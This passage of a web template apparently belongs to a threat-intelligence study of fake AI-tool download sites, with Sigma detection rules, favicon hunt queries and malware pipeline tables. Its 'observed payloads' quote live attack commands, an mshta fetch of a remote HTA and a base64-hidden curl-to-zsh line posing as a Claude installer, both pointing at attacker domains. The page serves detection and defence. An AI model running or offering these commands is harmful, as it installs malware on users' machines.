      - '\chrome.exe'
      - '\msedge.exe'
      - '\firefox.exe'
  selection_installer:
    Image|endswith:
      - '\setup.exe'
      - '\installer.exe'
      - '\install.exe'
    CurrentDirectory|contains: '\Downloads\'
    Signed: 'true'
  filter_known_vendors:
    SignatureStatus: 'Valid'
    Signature|contains:
      - 'Microsoft'
      - 'Google'
      - 'Zoom'
  condition: selection_parent and selection_installer and not filter_known_vendors
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-1">T1218.005</span>
    <div>
      <div class="det-rec-title">mshta fetching HTA from non-enterprise URL</div>
      <div class="det-rec-desc"><code>mshta.exe</code> spawned from <code>cmd.exe</code>, Run dialog, or terminal context fetching an HTA from an external domain. Covers Claude Code ClickFix Windows delivery via <code>download.version-516.com/claude</code>.</div>
    </div>
  </div>
  <details>
    <summary>Observed payloads (1)</summary>
<pre class="mi-payload-example"><code>mshta https://download.version-516.com/claude</code></pre>
  </details>
  <details>
    <summary>Example detection logic</summary>
<pre class="mi-payload-example"><code>title: Mshta Executing Remote HTA From Unusual Parent
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\mshta.exe'
    CommandLine|contains:
      - 'http://'
      - 'https://'
  selection_parent:
    ParentImage|endswith:
      - '\cmd.exe'
      - '\explorer.exe'
      - '\WindowsTerminal.exe'
  filter_enterprise:
    CommandLine|contains:
      - '.microsoft.com'
      - '.windows.com'
  condition: selection and selection_parent and not filter_enterprise
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-1">T1059.004</span>
    <div>
      <div class="det-rec-title">curl piped to shell from terminal (Mac developer targeting)</div>
      <div class="det-rec-desc">Detect <code>curl -s ... | zsh</code> or <code>curl ... | bash</code> where the URL domain is not a known package manager or vendor CDN. Claude Code install modal uses base64-concealed curl URLs on attacker-controlled domains.</div>
    </div>
  </div>
  <details>
    <summary>Observed payloads (2)</summary>
<pre class="mi-payload-example"><code># Social cover echo + malicious curl (Mac)
echo "Downloading Claude: https://claude.ai/install.sh" && curl -s $(echo '&lt;base64&gt;' | openssl base64 -d -A) | zsh

# Decoded payload URL (uneifoifow variant)
https://xprssit.com/curl/6df71b43667a2d1d9de3e88cba7e16fb11b4ddf67af64b853b903b3fa8ead500</code></pre>
  </details>
  <details>
    <summary>Example detection logic</summary>
<pre class="mi-payload-example"><code>title: Curl Piped to Shell From Non-Vendor Domain
logsource:
  category: process_creation
  product: macos
detection:
  selection:
    Image|endswith:
      - '/curl'
      - '/zsh'
      - '/bash'
    CommandLine|contains|all:
      - 'curl'
      - '|'
  filter_vendors:
    CommandLine|contains:
      - 'anthropic.com'
      - 'homebrew.sh'
      - 'github.com'
  condition: selection and not filter_vendors
level: high</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-na">INFRA</span>
    <div>
      <div class="det-rec-title">Favicon hash pivoting for infrastructure clustering</div>
      <div class="det-rec-desc">From one confirmed fake domain: fetch favicon, compute Murmur3 hash, query Shodan/URLScan. Campaigns reusing stolen favicons across dozens of domains surface immediately. ChatGPT hunt: 158 hits on OpenAI favicon pivot; Claude: 1,003 hits.</div>
    </div>
  </div>
  <details>
    <summary>Example hunt queries</summary>
<pre class="mi-payload-example"><code># URLScan favicon pivot (ChatGPT)
hash:9747c13cd87b36ebf2ab567b9d0bc2ff49b5a4f46f4f51e4d053024f579fb9a0 AND NOT page.domain:openai.com

# URLScan favicon pivot (Claude)
hash:816a55828befeb50fe8a9556cb92d80194efefbd3f4e04ccf694992dd8e085e3 AND NOT page.domain:claude.ai

# Shodan
http.favicon.hash:&lt;mmh3_int&gt;</code></pre>
  </details>
</div>

<div class="det-rec">
  <div class="det-rec-header">
    <span class="det-rec-tier tier-na">INFRA</span>
    <div>
      <div class="det-rec-title">Affiliate tracking backend fingerprint</div>
      <div class="det-rec-desc">The <code>/init/tracking.php</code> + <code>/init/pixel.php</code> endpoint pattern with UTM parameters (<code>fbclid</code>, <code>bid</code>, <code>tid</code>) indicates a paid traffic malvertising campaign. If this PHP structure reappears on another fake download page, it connects campaigns to the same kit or operator.</div>
    </div>
  </div>
  <details>
    <summary>Example detection logic</summary>
<pre class="mi-payload-example"><code># Proxy / DNS - hunt for sibling sites
cs-uri-stem: '/init/tracking.php'
cs-method: 'POST'
cs-uri-query|contains:
  - 'utm_source='
  - 'fbclid='

# URLScan pivot
page.url:"/init/tracking.php" AND filename:*.exe</code></pre>
  </details>
</div>
  </div>
</details>

    </section>
    <section class="study-chapter" id="research-evidence" aria-labelledby="masq-evidence">
      <h2 id="masq-evidence" data-trend-question="measurement">What does the measured evidence establish?</h2>
      <p class="study-lead" data-research-question="unknowns">Hunt evidence can establish what a reported lookalike served or offered during its collection window. It leaves affected-user counts, later execution, and credential loss unresolved. The weekly snapshots, pipeline aggregate and case reports measure different populations.</p>
      {% if site.data.masq_infra_history %}
      <h3>How the archived domain counts and lure labels varied by week</h3>
      {% assign history = site.data.masq_infra_history | sort %}
      {% assign first_week = history | first %}
      {% assign last_week = history | last %}
      <p class="study-prose">The archive recorded {{ first_week[1].total_domains }} domains in week {{ first_week[0] }} and {{ last_week[1].total_domains }} in week {{ last_week[0] }}. The final snapshot left {{ last_week[1].lure_types.unknown }} domains unclassified by lure type. More collected domains do not establish more successful deliveries.</p>
      <p class="study-chart-hint">Scroll charts horizontally or open the values table.</p>
      <figure class="study-series-figure">
        <figcaption class="study-caption" id="mi-volume-caption">Archived domains per snapshot · weeks {{ first_week[0] }} to {{ last_week[0] }}.</figcaption>
        <div class="study-series" tabindex="0" role="region" aria-labelledby="mi-volume-caption"><div id="mi-chart-volume"></div></div>
      </figure>
      <figure class="study-series-figure">
        <figcaption class="study-caption" id="mi-lure-caption">Counts for the six largest lure classes · weeks {{ first_week[0] }} to {{ last_week[0] }}. Each snapshot’s total domain count and all lure classes appear in the values table.</figcaption>
        <div class="study-series" tabindex="0" role="region" aria-labelledby="mi-lure-caption"><div id="mi-chart-lures"></div></div>
      </figure>
      <details class="study-disclosure study-values">
        <summary>Weekly domain counts and all lure classifications</summary>
        <div class="study-disclosure-body">
          <div class="trend-table-scroll" tabindex="0" role="region" aria-label="Weekly domain counts and lure classifications">
            <table class="study-data-table study-weekly-table">
              <thead><tr><th scope="col">Week</th><th scope="col">Domains</th><th scope="col">Lure counts in the export</th></tr></thead>
              <tbody>
              {% for week in history %}
                <tr><th scope="row">{{ week[0] }}</th><td>{{ week[1].total_domains }}</td><td>{% for lure in week[1].lure_types %}{{ lure[0] | replace: "_", " " | escape }} {{ lure[1] }}{% unless forloop.last %}, {% endunless %}{% endfor %}</td></tr>
              {% endfor %}
              </tbody>
            </table>
          </div>
        </div>
      </details>
      {% endif %}
<details class="study-disclosure" data-preview-omit="archive">
  <summary>Hunt and pipeline provenance, counts and supporting tables</summary>
  <div class="study-disclosure-body">
<p class="mi-meta">
  Hunt data: de-intel-pipeline &nbsp;·&nbsp;
  Pipeline records: {{ site.data.masq_infra.meta.record_count | default: "-" }}
  {% if site.data.masq_infra_hunts %}
  &nbsp;·&nbsp; {{ site.data.masq_infra_hunts.meta.hunt_count }} validated hunts
  &nbsp;·&nbsp; {{ site.data.masq_infra_hunts.meta.date_range }}
  {% endif %}
  {% if site.data.masq_infra.meta.last_updated %}
  &nbsp;·&nbsp; Aggregate updated: {{ site.data.masq_infra.meta.last_updated }}
  {% endif %}
</p>

<div class="mi-methodology">
<strong>Data:</strong> Validated de-intel-pipeline hunts (URLScan/sandbox-cited) + aggregate IOC pipeline (MalwareBazaar, ThreatFox, URLScan), payload-hash confirmed.
</div>

<div class="mi-stats">
  {% if site.data.masq_infra_hunts %}
  <div class="mi-stat">
    <div class="mi-stat-val">{{ site.data.masq_infra_hunts.meta.hunt_count }}</div>
    <div class="mi-stat-lbl">Validated hunts</div>
  </div>
  <div class="mi-stat">
    <div class="mi-stat-val">{{ site.data.masq_infra_hunts.meta.brands_targeted | size }}</div>
    <div class="mi-stat-lbl">Brands targeted</div>
  </div>
  <div class="mi-stat">
    <div class="mi-stat-val">{{ site.data.masq_infra_hunts.meta.confirmed_delivery_count }}</div>
    <div class="mi-stat-lbl">Confirmed delivery</div>
  </div>
  {% endif %}
  {% if site.data.masq_infra.meta.record_count %}
  <div class="mi-stat">
    <div class="mi-stat-val">{{ site.data.masq_infra.meta.record_count }}</div>
    <div class="mi-stat-lbl">Pipeline records</div>
  </div>
  {% endif %}
  {% if site.data.masq_infra.payload_summary %}
  <div class="mi-stat">
    <div class="mi-stat-val">{{ site.data.masq_infra.payload_summary.top_families | size }}</div>
    <div class="mi-stat-lbl">Payload families</div>
  </div>
  {% endif %}
  {% if site.data.masq_infra.campaigns %}
  <div class="mi-stat">
    <div class="mi-stat-val">{{ site.data.masq_infra.campaigns | size }}</div>
    <div class="mi-stat-lbl">Pipeline campaigns</div>
  </div>
  {% endif %}
</div>

<h2 id="pipeline-data">Aggregate Pipeline Data</h2>
<p>IOC-first pipeline records from confirmed payload reports and infrastructure hunts. Delivery chains shown only when URLScan captured the redirect sequence.</p>

{% if site.data.masq_infra.payload_summary %}
{% assign ps = site.data.masq_infra.payload_summary %}
<h3>Payload Class Breakdown</h3>
{% assign max_class = 1 %}
{% assign cb = ps.class_breakdown %}
{% for item in cb %}
  {% if item[1] > max_class %}
    {% assign max_class = item[1] %}
  {% endif %}
{% endfor %}
{% assign classes = "stealer,c2,rmm,loader,unknown" | split: "," %}
{% for cls in classes %}
{% assign cls_count = cb[cls] | default: 0 %}
{% assign bar_pct = cls_count | times: 100 | divided_by: max_class %}
<div class="mi-bar-wrap">
  <span class="mi-bar-label"><span class="mi-class-{{ cls }}">{{ cls }}</span></span>
  <div aria-hidden="true"><div class="mi-bar" style="width:{{ bar_pct }}%"></div></div>
  <span class="mi-bar-count">{{ cls_count }}</span>
</div>
{% endfor %}
{% endif %}

{% assign records = site.data.masq_infra.records %}
{% if records.size > 0 %}
<h3>Confirmed Delivery Domains (sample)</h3>
<div class="trend-table-scroll" tabindex="0" role="region" aria-label="Study data table">
<table class="mi-table">
  <thead><tr><th>Domain</th><th>IP</th><th>Class</th><th>First seen</th></tr></thead>
  <tbody>
    {% assign sorted = records | sort: "last_seen" | reverse %}
    {% for rec in sorted limit:15 %}
    <tr>
      <td class="mono">{{ rec.domain }}</td>
      <td class="mono muted">{{ rec.ip | default: "-" }}</td>
      <td><span class="mi-class-{{ rec.payload_class }}">{{ rec.payload_class }}</span></td>
      <td class="muted">{{ rec.first_seen | date: "%Y-%m-%d" }}</td>
    </tr>
    {% endfor %}
  </tbody>
</table>
</div>
{% else %}
<div class="mi-chain-notice">Pipeline records sparse or schema misaligned. Run collection pipeline or Streamlit review app to refresh <code>_data/masq_infra.json</code>.</div>
{% endif %}

{% assign fav_clusters = site.data.masq_infra.infrastructure_summary.favicon_clusters %}
{% if fav_clusters.size > 0 %}
<h3>Favicon Clusters</h3>
<div class="trend-table-scroll" tabindex="0" role="region" aria-label="Study data table">
<table class="mi-table">
  <thead><tr><th>Hash</th><th>Domains</th><th>Sample</th></tr></thead>
  <tbody>
    {% for fc in fav_clusters %}
    <tr>
      <td class="mono"><a href="https://www.shodan.io/search?query=http.favicon.hash:{{ fc.favicon_hash }}" target="_blank" rel="noopener">{{ fc.favicon_hash }}</a></td>
      <td>{{ fc.count }}</td>
      <td class="mono muted">{{ fc.sample_domain }}</td>
    </tr>
    {% endfor %}
  </tbody>
</table>
</div>
{% endif %}
  </div>
</details>

    </section>
  </article>
</div>

{% if site.data.masq_infra_history %}
<script>
  window.MASQ_HISTORY = {{ site.data.masq_infra_history | jsonify }};
</script>
<script src="{{ '/assets/js/masq-infra-history.js' | relative_url }}"></script>
{% endif %}

<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.10.0/styles/atom-one-dark.min.css">
<script src="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.10.0/highlight.min.js"></script>
<script>
if (typeof hljs !== 'undefined') {
  document.querySelectorAll('.mi-payload-example code, .logic-block code').forEach(function(el) {
    var text = el.textContent || el.innerText;
    var lang = /logsource:|condition:/.test(text) ? 'yaml' : 'bash';
    el.className = 'language-' + lang;
    hljs.highlightElement(el);
  });
}
</script>

<script type="module" src="{{ '/assets/js/study-reference-links.mjs' | relative_url }}"></script>
